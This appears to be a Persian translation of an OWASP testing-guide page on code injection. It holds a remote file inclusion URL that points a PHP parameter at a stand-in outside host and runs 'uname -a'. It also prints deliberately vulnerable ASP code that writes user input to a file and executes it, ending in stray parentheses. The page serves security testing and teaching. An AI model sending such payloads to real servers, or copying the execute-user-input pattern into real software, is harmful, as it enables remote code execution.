# آزمایش تزریق کد

*Testing for Code Injection*

|شناسه          |
|------------|
|WSTG-INPV-11|

## خلاصه

این بخش توضیح می‌دهد آزمایش‌کننده چطور می‌تواند بررسی کند آیا می‌شود کدی را به‌عنوان ورودی در یک صفحه وب وارد کرد و کاری کرد که وب‌سرور آن را اجرا کند یا نه.

در آزمایش [تزریق کد](https://owasp.org/www-community/attacks/Code_Injection)، آزمایش‌کننده ورودی‌ای می‌فرستد که وب‌سرور آن را به‌عنوان کد پویا یا فایل گنجانده‌شده پردازش می‌کند. این آزمون‌ها می‌توانند موتورهای اسکریپت‌نویسی مختلف سمت سرور، مثل ASP یا PHP، را هدف بگیرند. برای محافظت در برابر این حملات باید اعتبارسنجی ورودی مناسب و شیوه‌های کدنویسی امن به کار گرفته شود.

## اهداف آزمایش

- نقاط تزریق برنامه را پیدا کنید؛ جاهایی که می‌توانید در آن‌ها کد تزریق کنید.
- شدت تزریق را ارزیابی کنید.

## روش انجام آزمایش

### آزمایش جعبه‌سیاه

#### آزمایش آسیب‌پذیری‌های تزریق PHP

با استفاده از رشته پرس‌وجو (querystring)، آزمایش‌کننده می‌تواند کد تزریق کند (در این مثال، یک URL مخرب) تا به‌عنوان بخشی از فایل گنجانده‌شده پردازش شود:

`http://www.example.com/uptime.php?pin=http://www.example2.com/packx1/cs.jpg?&cmd=uname%20-a`

> URL مخرب به‌عنوان پارامتر صفحه PHP پذیرفته می‌شود و بعداً از آن مقدار در یک فایل گنجانده‌شده استفاده خواهد شد.

### آزمایش جعبه‌خاکستری

#### آزمایش آسیب‌پذیری‌های تزریق کد ASP

کد ASP را از نظر ورودی کاربری که در توابع اجرا به کار می‌رود بررسی کنید. آیا کاربر می‌تواند در فیلد ورودی Data فرمان وارد کند؟ اینجا کد ASP ورودی را در یک فایل ذخیره می‌کند و سپس همان فایل را اجرا می‌کند:

```asp
<%
If not isEmpty(Request( "Data" ) ) Then
Dim fso, f
'User input Data is written to a file named data.txt
Set fso = CreateObject("Scripting.FileSystemObject")
Set f = fso.OpenTextFile(Server.MapPath( "data.txt" ), 8, True)
f.Write Request("Data") & vbCrLf
f.close
Set f = nothing
Set fso = Nothing

'Data.txt is executed
Server.Execute( "data.txt" )

Else
%>

<form>
<input name="Data" /><input type="submit" name="Enter Data" />

</form>
<%
End If
%>)))
```

### منابع

- [Security Focus](http://www.securityfocus.com)
- [Insecure.org](http://www.insecure.org)
- [Wikipedia](http://www.wikipedia.org)
- [Reviewing Code for OS Injection](https://wiki.owasp.org/index.php/OS_Injection)
